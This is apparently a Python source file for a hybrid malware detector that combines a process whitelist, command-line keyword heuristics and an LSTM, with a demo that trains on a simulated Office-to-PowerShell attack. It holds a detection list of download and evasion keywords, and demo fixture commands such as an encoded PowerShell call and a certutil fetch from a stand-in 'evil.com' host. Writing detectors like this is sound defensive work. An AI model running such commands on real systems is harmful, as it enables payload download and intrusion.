"""
Hybrid Deep Learning Malware Detector

Features:
- Strict process whitelisting
- Context-aware heuristics
- LSTM sequence modeling
- Robust input validation and error handling
"""
import pandas as pd
import numpy as np
from malware_detector import AdvancedSequenceDetector


class ImprovedDeepLearningDetector(AdvancedSequenceDetector):
    """
    Hybrid malware detector combining:
    - Whitelist-based filtering
    - Contextual heuristics
    - LSTM-based sequence modeling
    """

    def __init__(self, window_size=20):
        super().__init__(window_size)
        from Shared_Utils.config import config

        # Processes considered safe by default
        self.whitelist_processes = {
            'svchost', 'csrss', 'lsass', 'winlogon', 'services',
            'smss', 'dwm', 'wininit', 'explorer', 'sihost',
            'taskhostw', 'runtimebroker', 'audiodg', 'conhost',
            'backgroundtaskhost', 'consent', 'fontdrvhost',
            'searchprotocolhost', 'searchfilterhost', 'searchindexer',
            'applicationframehost', 'systemsettings', 'shellexperiencehost',
            'windowsterminal', 'openconsole', 'calculatorapp',
            'chrome', 'firefox', 'msedge', 'msedgewebview2', 'opera',
            'devenv', 'code', 'pycharm64', 'idea64', 'git',
            'dotnet', 'msbuild', 'node', 'python', 'java',
            'msmpeng', 'mssense'
        }

        self.alert_threshold = config.ALERT_THRESHOLD
        self.whitelist_ratio = config.WHITELIST_RATIO

        # Keywords that indicate suspicious behavior in commands
        self.suspicious_keywords = [
            'downloadstring', 'invoke-webrequest', 'iwr',
            'curl', 'certutil', 'bitsadmin',
            'frombase64string', 'reflection.assembly',
            'amsiutils', '-enc', 'encodedcommand',
            'bypass', 'hidden'
        ]

    def _validate_input(self, df: pd.DataFrame) -> bool:
        """
        Ensures the dataframe has required columns and is not empty.
        """
        if df is None or len(df) == 0:
            return False

        df.columns = [c.lower() for c in df.columns]
        required = {'name'}
        return required.issubset(df.columns)

    def is_whitelisted(self, df: pd.DataFrame) -> bool:
        """
        Returns True if the majority of processes in the sequence are in the whitelist.
        """
        process_names = (
            df['name']
            .astype(str)
            .str.lower()
            .str.replace('.exe', '', regex=False)
        )

        whitelisted_count = sum(name in self.whitelist_processes for name in process_names)
        return (whitelisted_count / len(process_names)) >= self.whitelist_ratio


    def analyze_context(self, df: pd.DataFrame):
        """
        Performs heuristic scoring based on parent-child relationships and suspicious commands.
        Returns list of suspicious patterns and a heuristic score.
        """
        df = df.copy()
        df.columns = [c.lower() for c in df.columns]

        pid_map = {row['pid']: row for _, row in df.iterrows() if 'pid' in df.columns}

        suspicious_patterns = []
        heuristic_score = 0

        office_apps = ['winword', 'excel', 'outlook', 'powerpnt']
        script_engines = ['powershell', 'cmd', 'wscript', 'cscript']

        for _, row in df.iterrows():
            child_name = str(row.get('name', '')).lower()
            cmdline = str(row.get('cmdline', '')).lower()
            parent_name = ""
            parent_pid = row.get('parent_pid')

            if pd.notna(parent_pid) and parent_pid in pid_map:
                parent_name = str(pid_map[parent_pid].get('name', '')).lower()

            # Office application spawning scripts is considered high risk
            if any(o in parent_name for o in office_apps):
                if any(s in child_name for s in script_engines):
                    suspicious_patterns.append(f"{parent_name} -> {child_name}")
                    heuristic_score += 40

            # Suspicious command-line keywords
            if any(k in cmdline for k in self.suspicious_keywords):
                suspicious_patterns.append(f"Suspicious cmd: {child_name}")
                heuristic_score += 50

        return suspicious_patterns, min(heuristic_score, 100)

    def predict(self, df: pd.DataFrame):
        """
        Performs a hybrid prediction combining whitelist, heuristics, and LSTM model output.
        """
        # Validate input
        if not self._validate_input(df):
            return {
                'is_malicious': False,
                'malicious_probability': 0.0,
                'benign_probability': 1.0,
                'explanation': ['Invalid or empty input'],
                'whitelisted': False
            }

        df = df.copy()
        df.columns = [c.lower() for c in df.columns]

        # Analyze context heuristics
        context_patterns, heuristic_score = self.analyze_context(df)

        # Whitelist bypass if no suspicious patterns
        if self.is_whitelisted(df) and not context_patterns:
            return {
                'is_malicious': False,
                'malicious_probability': 0.01,
                'benign_probability': 0.99,
                'explanation': ['Whitelisted benign activity'],
                'whitelisted': True
            }

        # Predict with LSTM
        try:
            result = super().predict(df)
        except Exception as e:
            return {
                'is_malicious': False,
                'malicious_probability': 0.0,
                'benign_probability': 1.0,
                'explanation': [f'LSTM error: {str(e)}'],
                'whitelisted': False
            }

        # Ensure valid probability
        lstm_score = float(np.nan_to_num(result.get('malicious_probability', 0.0)))

        # Combine LSTM score with heuristic
        final_score = lstm_score + (heuristic_score / 200.0)
        final_score = min(final_score, 1.0)

        is_malicious = final_score >= self.alert_threshold

        explanation = result.get('explanation', [])
        explanation += context_patterns

        return {
            'is_malicious': is_malicious,
            'malicious_probability': round(final_score, 4),
            'benign_probability': round(1 - final_score, 4),
            'explanation': explanation,
            'whitelisted': False,
            'heuristic_score': heuristic_score
        }

#TO TRAIN LSTM
def main():
    import pandas as pd

    print("="*80)
    print(" HYBRID MALWARE DETECTOR DEMO")
    print("="*80)

    # Normal processes
    dev = pd.DataFrame([
        {'pid': 1, 'name': 'explorer.exe'},
        {'pid': 2, 'name': 'code.exe'},
        {'pid': 3, 'name': 'node.exe'}
    ])

    # Simulated attack sequence
    attack = pd.DataFrame([
        {'pid': 10, 'name': 'winword.exe'},
        {
            'pid': 11,
            'parent_pid': 10,
            'name': 'powershell.exe',
            'cmdline': 'powershell -EncodedCommand AAA'
        },
        {
            'pid': 12,
            'parent_pid': 11,
            'name': 'cmd.exe',
            'cmdline': 'cmd /c certutil http://evil.com'
        }
    ])

    detector = ImprovedDeepLearningDetector(window_size=10)

    print("\nTraining...")
    X = [dev]*20 + [attack]*20
    y = [0]*20 + [1]*20
    detector.train(X, y, epochs=3)

    print("\n--- NORMAL PROCESSES ---")
    print(detector.predict(dev))

    print("\n--- ATTACK SEQUENCE ---")
    print(detector.predict(attack))


if __name__ == "__main__":
    main()
